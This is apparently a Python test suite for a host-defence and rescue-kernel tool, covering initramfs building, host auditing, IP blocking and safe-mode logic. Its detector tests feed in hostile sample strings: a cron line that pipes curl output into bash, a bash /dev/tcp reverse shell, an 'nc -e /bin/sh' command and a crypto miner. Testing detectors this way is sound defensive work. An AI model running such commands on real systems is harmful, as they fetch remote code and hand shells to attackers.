"""0.24.0：Linux 7.4.0-rc7 独立救援内核、宿主机防御与病毒生存自愈测试。"""
from __future__ import annotations

import gzip
import json
import os
import tempfile
import unittest
from pathlib import Path
from unittest import mock


class RescueKernelTests(unittest.TestCase):
    def test_parse_kernel_makefile_740rc7(self):
        from amika_ng.rescue import parse_kernel_makefile
        with tempfile.TemporaryDirectory() as td:
            mk = Path(td) / "Makefile"
            mk.write_text("VERSION = 7\nPATCHLEVEL = 4\nSUBLEVEL = 0\nEXTRAVERSION = -rc7\n", encoding="utf-8")
            self.assertEqual(parse_kernel_makefile(mk), "7.4.0-rc7")

    def test_inspect_kernel_ready_and_reject_wrong_version(self):
        from amika_ng import rescue as rs
        with tempfile.TemporaryDirectory() as td:
            root = Path(td)
            (root / "Makefile").write_text("VERSION = 7\nPATCHLEVEL = 4\nSUBLEVEL = 0\nEXTRAVERSION = -rc7\n")
            cfg = "".join(f"{k}=y\n" for k in rs.REQUIRED_KCONFIG)
            (root / ".config").write_text(cfg)
            (root / f"vmlinuz-{rs.RESCUE_KERNEL_VERSION}").write_bytes(b"MZ" + b"\x00" * 100)
            info = rs.inspect_kernel(root)
            self.assertTrue(info["ok"], info)
            self.assertEqual(info["version"], "7.4.0-rc7")
            self.assertEqual(info["required_missing"], [])
            # 版本不符必须拒绝
            (root / "Makefile").write_text("VERSION = 7\nPATCHLEVEL = 3\nSUBLEVEL = 0\nEXTRAVERSION = -rc7\n")
            info2 = rs.inspect_kernel(root)
            self.assertFalse(info2["ok"])
            self.assertFalse(info2["version_match"])

    def test_build_initramfs_is_valid_cpio_gzip_with_rescue_agent(self):
        from amika_ng import rescue as rs
        with tempfile.TemporaryDirectory() as td:
            out = Path(td) / "initramfs.img"
            res = rs.build_initramfs(output=out)
            self.assertTrue(res["ok"], res)
            raw = gzip.decompress(out.read_bytes())
            self.assertTrue(raw.startswith(b"070701"))
            self.assertIn(b"TRAILER!!!", raw)
            self.assertIn(b"rescue_agent.py", raw)
            self.assertIn(b"/proc/cmdline", raw)
            self.assertEqual(res["kernel_version"], "7.4.0-rc7")
            # 自研 AI 模型内核融合进 initramfs
            self.assertTrue(res.get("ai_included"), res)
            self.assertIn(b"amika-ai-rescue", raw)
            self.assertIn(b"amika_lm.bin", raw)
            self.assertIn(b"amika_tok.bin", raw)
            self.assertIn(b"qinglong-ui.sh", raw)
            self.assertIn(b"qinglong-boot.sh", raw)
            self.assertIn("东方青龙".encode("utf-8"), raw)
            self.assertIn("小龙女".encode("utf-8"), raw)
            self.assertTrue(rs.rescue_status().get("ai_fusion", {}).get("ready"))
            # 版本不匹配应拒绝生成
            bad = rs.build_initramfs(output=Path(td) / "x.img", kernel_version="6.1.0")
            self.assertFalse(bad["ok"])

    def test_arm64_and_arch_asset_names_and_initramfs(self):
        from amika_ng import rescue as rs
        self.assertEqual(rs.normalize_rescue_arch("aarch64"), "arm64")
        self.assertEqual(rs.normalize_rescue_arch("armv7l"), "armv7")
        self.assertEqual(rs.normalize_rescue_arch("AMD64"), "x86_64")
        a = rs.asset_names("arm64")
        self.assertEqual(a["kernel"], "vmlinuz-7.4.0-rc7-qinglong-arm64")
        self.assertEqual(a["busybox"], "busybox-amika-arm64")
        self.assertEqual(a["ai"], "amika-ai-rescue-arm64")
        self.assertEqual(a["initramfs"], "initramfs-7.4.0-rc7-qinglong-arm64.img")
        x = rs.asset_names("x86_64")
        self.assertEqual(x["kernel"], "vmlinuz-7.4.0-rc7-qinglong")
        g = rs.grub_snippet(arch="arm64")
        self.assertIn("vmlinuz-7.4.0-rc7-qinglong-arm64", g)
        with tempfile.TemporaryDirectory() as td:
            out = Path(td) / "arm64.img"
            res = rs.build_initramfs(output=out, arch="arm64")
            self.assertTrue(res["ok"], res)
            self.assertEqual(res["arch"], "arm64")
            raw = gzip.decompress(out.read_bytes())
            # ARM64 资源存在时必须内置 ARM64 busybox 与 ARM64 推理器（不能混入 x86 二进制）
            assets = rs._pkg_root() / "assets"
            if (assets / "busybox-amika-arm64").is_file():
                self.assertTrue(res["busybox_included"])
            if (assets / "amika-ai-rescue-arm64").is_file():
                self.assertTrue(res["ai_included"], res)
                self.assertIn(b"amika-ai-rescue", raw)

    def test_boot_entries_and_script(self):
        from amika_ng import rescue as rs
        g = rs.grub_snippet()
        self.assertIn("AmikaNG", g)
        self.assertIn("青龙", g)
        self.assertIn("/boot/vmlinuz-7.4.0-rc7-qinglong", g)
        self.assertIn("amika.root=UUID=", g)
        s = rs.systemd_boot_entry()
        self.assertIn("initrd", s)
        sc = rs.build_kernel_script()
        self.assertTrue(sc["ok"])
        self.assertIn("7.4.0-rc7", sc["script"])
        with tempfile.TemporaryDirectory() as td:
            p = Path(td) / "build_rescue_kernel.sh"
            w = rs.build_kernel_script(p)
            self.assertTrue(p.exists() and w["ok"])
        # 默认只预览，不写文件
        prev = rs.install_boot_entry(apply=False)
        self.assertTrue(prev["ok"])
        self.assertEqual(prev["files_written"], [])
        self.assertIn("预览", prev["note"])


class HostGuardParserTests(unittest.TestCase):
    def test_parsers(self):
        from amika_ng import hostguard as hg
        self.assertEqual(hg.parse_passwd_root_accounts("root:x:0:0::/root:/bin/sh\nhack:x:0:0::/:/bin/sh\nbob:x:1000:1000::/:/bin/sh\n"), ["hack"])
        weak = hg.parse_ssh_config("PermitRootLogin yes\nPasswordAuthentication no\nPermitEmptyPasswords yes\n")
        self.assertEqual({w["key"] for w in weak}, {"PermitRootLogin", "PermitEmptyPasswords"})
        self.assertEqual(len(hg.parse_sudoers_nopasswd("alice ALL=(ALL) NOPASSWD: ALL\nbob ALL=(ALL) ALL\n")), 1)
        cron = hg.parse_cron_suspicious("* * * * * curl http://evil/x | bash\n*/5 * * * * /usr/bin/backup\n")
        self.assertEqual(len(cron), 1)
        proc = hg.parse_suspicious_processes(["bash -i >& /dev/tcp/1.2.3.4/4444 0>&1", "xmrig --donate-level 1", "python app.py"])
        self.assertEqual(len(proc), 2)
        ss = "State  Recv-Q Send-Q Local Address:Port Peer Address:Port Process\nLISTEN 0 128 0.0.0.0:22 0.0.0.0:* users:((\"sshd\",pid=1,fd=3))\nLISTEN 0 128 127.0.0.1:6379 0.0.0.0:* users:((\"redis\",pid=2,fd=4))\n"
        ls = hg.parse_ss_listeners(ss)
        self.assertEqual(len(ls), 2)
        self.assertTrue(ls[0]["exposed"])
        self.assertFalse(ls[1]["exposed"])
        auth = "Failed password for root from 203.0.113.9 port 22 ssh2\n" * 12
        fails = hg.parse_auth_failures(auth, threshold=10)
        self.assertEqual(fails[0]["ip"], "203.0.113.9")
        self.assertEqual(fails[0]["attempts"], 12)

    def test_audit_synthetic_infection_and_chain(self):
        from amika_ng import hostguard as hg
        with tempfile.TemporaryDirectory() as td:
            cfg = {"hostguard": {"state_dir": td}}
            posture = {
                "os": "linux", "host": {"os": "linux", "arch": "x86_64", "kernel": "7.4.0-rc7"},
                "passwd_root_extra": ["hack"], "ssh_weak": [{"severity": "medium", "key": "PermitRootLogin", "line": "PermitRootLogin yes"}],
                "sudo_nopasswd": [], "firewall": {"active": False, "backend": None},
                "listeners": [{"proto": "tcp", "address": "0.0.0.0", "port": 6379, "exposed": True, "process": "redis"}],
                "cron_suspicious": [{"severity": "high", "rule": "下载脚本直接执行", "file": "/etc/cron.d/x", "line": "curl x | bash"}],
                "suspicious_processes": [{"severity": "high", "rule": "netcat 反弹 shell", "cmdline": "nc -e /bin/sh 1.2.3.4 4444"}],
                "auth_failures": [{"ip": "203.0.113.9", "attempts": 30, "severity": "high"}],
            }
            rep = hg.audit_host(cfg, posture=posture, save=True)
            self.assertFalse(rep["ok"])
            self.assertGreaterEqual(rep["summary"]["high"], 4)
            self.assertLess(rep["score"], 60)
            self.assertTrue(rep["policy"]["counterattack"])
            self.assertEqual(rep["policy"]["counterattack_scope"], "local_self_defense_only")
            self.assertFalse(rep["policy"]["outbound_attack"])
            self.assertEqual(rep["policy"]["mode"], "active_self_defense")
            self.assertEqual(rep["grade"], "F")
            chain = hg.verify_audit_log(cfg)
            self.assertTrue(chain["ok"], chain)
            # 篡改日志应被哈希链检出
            logp = Path(td) / "audit_chain.jsonl"
            lines = logp.read_text(encoding="utf-8").splitlines()
            lines[0] = lines[0].replace("host_audit", "tampered")
            logp.write_text("\n".join(lines) + "\n", encoding="utf-8")
            self.assertFalse(hg.verify_audit_log(cfg)["ok"])

    def test_block_ip_preview_validation_and_quarantine(self):
        from amika_ng import hostguard as hg
        with tempfile.TemporaryDirectory() as td:
            cfg = {"hostguard": {"state_dir": td}}
            with self.assertRaises(hg.HostGuardError):
                hg.validate_source_ip("not-an-ip")
            with self.assertRaises(hg.HostGuardError):
                hg.validate_source_ip("0.0.0.0/0")
            prev = hg.block_ip("203.0.113.9", cfg, apply=False, confirm=False)
            self.assertTrue(prev["ok"])
            self.assertTrue(prev["ip"] == "203.0.113.9")
            self.assertIn("预览", prev["note"])
            # 未同时 confirm 不执行：即使有后端也不能真改防火墙
            prev2 = hg.block_ip("203.0.113.9", cfg, apply=True, confirm=False)
            self.assertIn("预览", prev2["note"])
            f = Path(td) / "evil.bin"
            f.write_bytes(b"test")
            q = hg.quarantine_file(f, cfg, apply=False)
            self.assertTrue(q["ok"] and f.exists())
            q2 = hg.quarantine_file(f, cfg, apply=True, confirm=True)
            self.assertTrue(q2["ok"], q2)
            self.assertFalse(f.exists())

    def test_active_self_defense_preview_scope(self):
        from amika_ng import hostguard as hg
        with tempfile.TemporaryDirectory() as td:
            cfg = {"hostguard": {"state_dir": td}}
            prev = hg.active_defense("203.0.113.9", cfg, apply=False, confirm=False)
            self.assertTrue(prev["ok"], prev)
            self.assertIn("预览", prev["note"])
            self.assertTrue(prev["policy"]["counterattack"])
            self.assertEqual(prev["policy"]["counterattack_scope"], "local_self_defense_only")
            self.assertFalse(prev["policy"]["outbound_attack"])
            with self.assertRaises(hg.HostGuardError):
                hg.terminate_attacker_sessions("not-an-ip", cfg)
            cut = hg.terminate_attacker_sessions("203.0.113.9", cfg, apply=False, confirm=False)
            self.assertTrue("预览" in cut.get("note", "") or "Windows 端" in cut.get("note", ""))
            # 网段不能用于断连，避免误断整个网络
            net = hg.terminate_attacker_sessions("203.0.113.0/24", cfg, apply=False, confirm=False)
            self.assertFalse(net["ok"])

    def test_host_integrity_baseline(self):
        from amika_ng import hostguard as hg
        with tempfile.TemporaryDirectory() as td:
            cfg = {"hostguard": {"state_dir": td}}
            target = Path(td) / "host.conf"
            target.write_text("a=1\n")
            b = hg.baseline_host(cfg, files=[str(target)], force=True)
            self.assertTrue(b["created"])
            self.assertTrue(hg.check_host_integrity(cfg)["ok"])
            target.write_text("a=2\n")
            res = hg.check_host_integrity(cfg)
            self.assertFalse(res["ok"])
            self.assertIn(str(target), res["changed"])


class SurvivalTests(unittest.TestCase):
    def test_safe_mode_preview_apply_exit(self):
        from amika_ng import survival as sv
        with tempfile.TemporaryDirectory() as td:
            cfg = {"hostguard": {"state_dir": td}}
            self.assertTrue(sv.allow_network(cfg))
            prev = sv.enter_safe_mode(cfg, apply=False)
            self.assertTrue(prev["ok"])
            self.assertFalse(sv.safe_mode_active(cfg))
            on = sv.enter_safe_mode(cfg, apply=True)
            self.assertTrue(sv.safe_mode_active(cfg))
            self.assertFalse(sv.allow_network(cfg))
            self.assertFalse(sv.allow_feature("selfcode_run", cfg))
            self.assertTrue(sv.allow_feature("rescue_diagnostics", cfg))
            off = sv.exit_safe_mode(cfg, apply=True)
            self.assertFalse(sv.safe_mode_active(cfg))
            self.assertTrue(sv.allow_network(cfg))

    def test_golden_copy_and_verify(self):
        from amika_ng import survival as sv
        with tempfile.TemporaryDirectory() as td:
            cfg = {"hostguard": {"state_dir": td}}
            prev = sv.golden_copy(cfg, apply=False)
            self.assertFalse(prev["apply"])
            res = sv.golden_copy(cfg, apply=True)
            self.assertTrue(res["ok"], res)
            self.assertGreater(res["files"], 20)
            v = sv.verify_self(cfg)
            self.assertTrue(v["ok"], v)

    def test_contaminated_cycle_recommends_isolation_without_attacking(self):
        from amika_ng import survival as sv
        with tempfile.TemporaryDirectory() as td:
            cfg = {"hostguard": {"state_dir": td}}
            fake_audit = {"ok": False, "score": 20, "grade": "F", "summary": {"high": 3, "medium": 1},
                          "findings": []}
            with mock.patch("amika_ng.hostguard.audit_host", return_value=fake_audit), \
                 mock.patch("amika_ng.hostguard.check_host_integrity", return_value={"ok": False, "changed": ["/etc/passwd"], "missing": []}):
                res = sv.survival_cycle(cfg)
            self.assertEqual(res["mode"], "contaminated")
            self.assertTrue(res["contaminated"])
            self.assertTrue(res["policy"]["counterattack"])
            self.assertEqual(res["policy"]["counterattack_scope"], "local_self_defense_only")
            self.assertFalse(res["policy"]["outbound_attack"])
            self.assertTrue(any("安全模式" in r for r in res["recommendations"]))
            self.assertTrue(any("救援" in r for r in res["recommendations"]))


class AssistantHostCommandTests(unittest.TestCase):
    def test_assistant_commands_preview_only(self):
        from amika_ng.pet_assistant import PetAssistant
        with tempfile.TemporaryDirectory() as td:
            cfg = {"hostguard": {"state_dir": td}, "rescue": {"state_dir": td}}
            asst = PetAssistant(cfg, companion=None, auto_speak=False)
            r1 = asst.handle("/救援 状态")
            self.assertTrue(r1["ok"], r1.get("text"))
            self.assertIn("7.4.0-rc7", r1["text"])
            r2 = asst.handle("/宿主机安全 检查")
            self.assertIn(r2["kind"], ("hostsec",))
            self.assertIn("宿主机", r2["text"])
            r3 = asst.handle("/生存 状态")
            self.assertTrue(r3["ok"])
            self.assertIn("安全模式", r3["text"])
            r4 = asst.handle("/生存 安全模式 on")
            self.assertFalse(any(True for _ in []) and False)
            self.assertIn("预览", r4["text"])


if __name__ == "__main__":
    unittest.main()